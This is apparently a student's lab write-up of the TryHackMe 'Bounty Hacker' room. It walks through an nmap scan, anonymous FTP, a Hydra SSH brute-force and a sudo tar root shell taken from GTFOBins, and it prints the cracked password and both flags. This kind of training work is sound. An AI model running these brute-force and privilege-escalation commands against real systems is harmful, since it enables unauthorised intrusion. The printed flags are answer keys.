# Lab 5: TryHackMe – Bounty Hacker
- NAME: MUHAMMAD QAYYUM BIN MOHD SYAHRIL
- STUDENT ID: 52215226074 

## 1. Target
- Platform: TryHackMe
- Room: [Bounty Hacker](https://tryhackme.com/room/cowboyhacker)
- Difficulty: Easy
- Target IP: `10.49.167.63`

![Target IP](images/target_ip.png)

## 2. Methodology
1. Reconnaissance — port/service scan with Nmap
2. Enumeration — anonymous FTP access to retrieve files
3. Credential attack — Hydra brute-force against SSH
4. Initial access — SSH login, capture user flag
5. Privilege escalation — abuse of sudo `tar` permissions
6. Root access — capture root flag

Tools used: `nmap`, `ftp`, `hydra`, `ssh`, `tar` (via GTFOBins)

## 3. Steps

### Step 1: Reconnaissance
Ran an Nmap scan to find open ports and services:
```
nmap -sC -sV -oN nmap_initial.txt 10.49.167.63
```
Found three open ports: 21 (FTP - vsftpd 3.0.5), 22 (SSH - OpenSSH 8.2p1), 80 (HTTP - Apache 2.4.41).

![Nmap scan](images/nmap.png)

### Step 2: FTP Enumeration
FTP allowed anonymous login. Connected to the FTP server:
```
ftp 10.49.167.63
```
![FTP login](images/ftp_login.png)

Listed the directory and found two files: `locks.txt` and `task.txt`.

![FTP file listing](images/ftp_listing.png)

Downloaded both files:
```
get locks.txt
get task.txt
```
![Downloading files](images/ftp_get_files.png)

`task.txt` was a note signed by a user "lin" — giving a likely SSH username. `locks.txt` turned out to be a custom password wordlist.

![task.txt and locks.txt contents](images/task_locks.png)

### Step 3: Brute-force SSH credentials
Used Hydra with username `lin` and the `locks.txt` wordlist:
```
hydra -l lin -P locks.txt ssh://10.49.167.63
```
Valid credentials found: `lin : RedDr4gonSynd1cat3`

![Hydra result](images/hydra.png)

### Step 4: Initial Access
Logged in via SSH with the discovered credentials:
```
ssh lin@10.49.167.63
```
![SSH login](images/ssh_login.png)

Found and read the user flag in `~/Desktop`:
```
cat user.txt
```
**User flag:** `THM{CR1M3_SyNd1C4T3}`

![User flag](images/user_flag.png)

### Step 5: Privilege Escalation
Checked sudo permissions:
```
sudo -l
```
Found `lin` could run `/bin/tar` as root with no restrictions.

![sudo -l output](images/sudo_l.png)

Used a GTFOBins `tar` exploit to spawn a root shell:
```
sudo /bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```
![Root shell](images/root_shell.png)

### Step 6: Root Flag
```
cat /root/root.txt
```
**Root flag:** `THM{80UN7Y_h4cK3r}`

![Root flag](images/root_flag.png)

## 4. Flags
- User flag: `THM{CR1M3_SyNd1C4T3}`
- Root flag: `THM{80UN7Y_h4cK3r}`

## 5. Lessons Learned
- Anonymous FTP access can leak sensitive files like credentials or hints.
- Weak/custom password lists are vulnerable to targeted brute-force attacks.
- Misconfigured `sudo` permissions on binaries like `tar` (listed on GTFOBins) can lead directly to full root compromise.
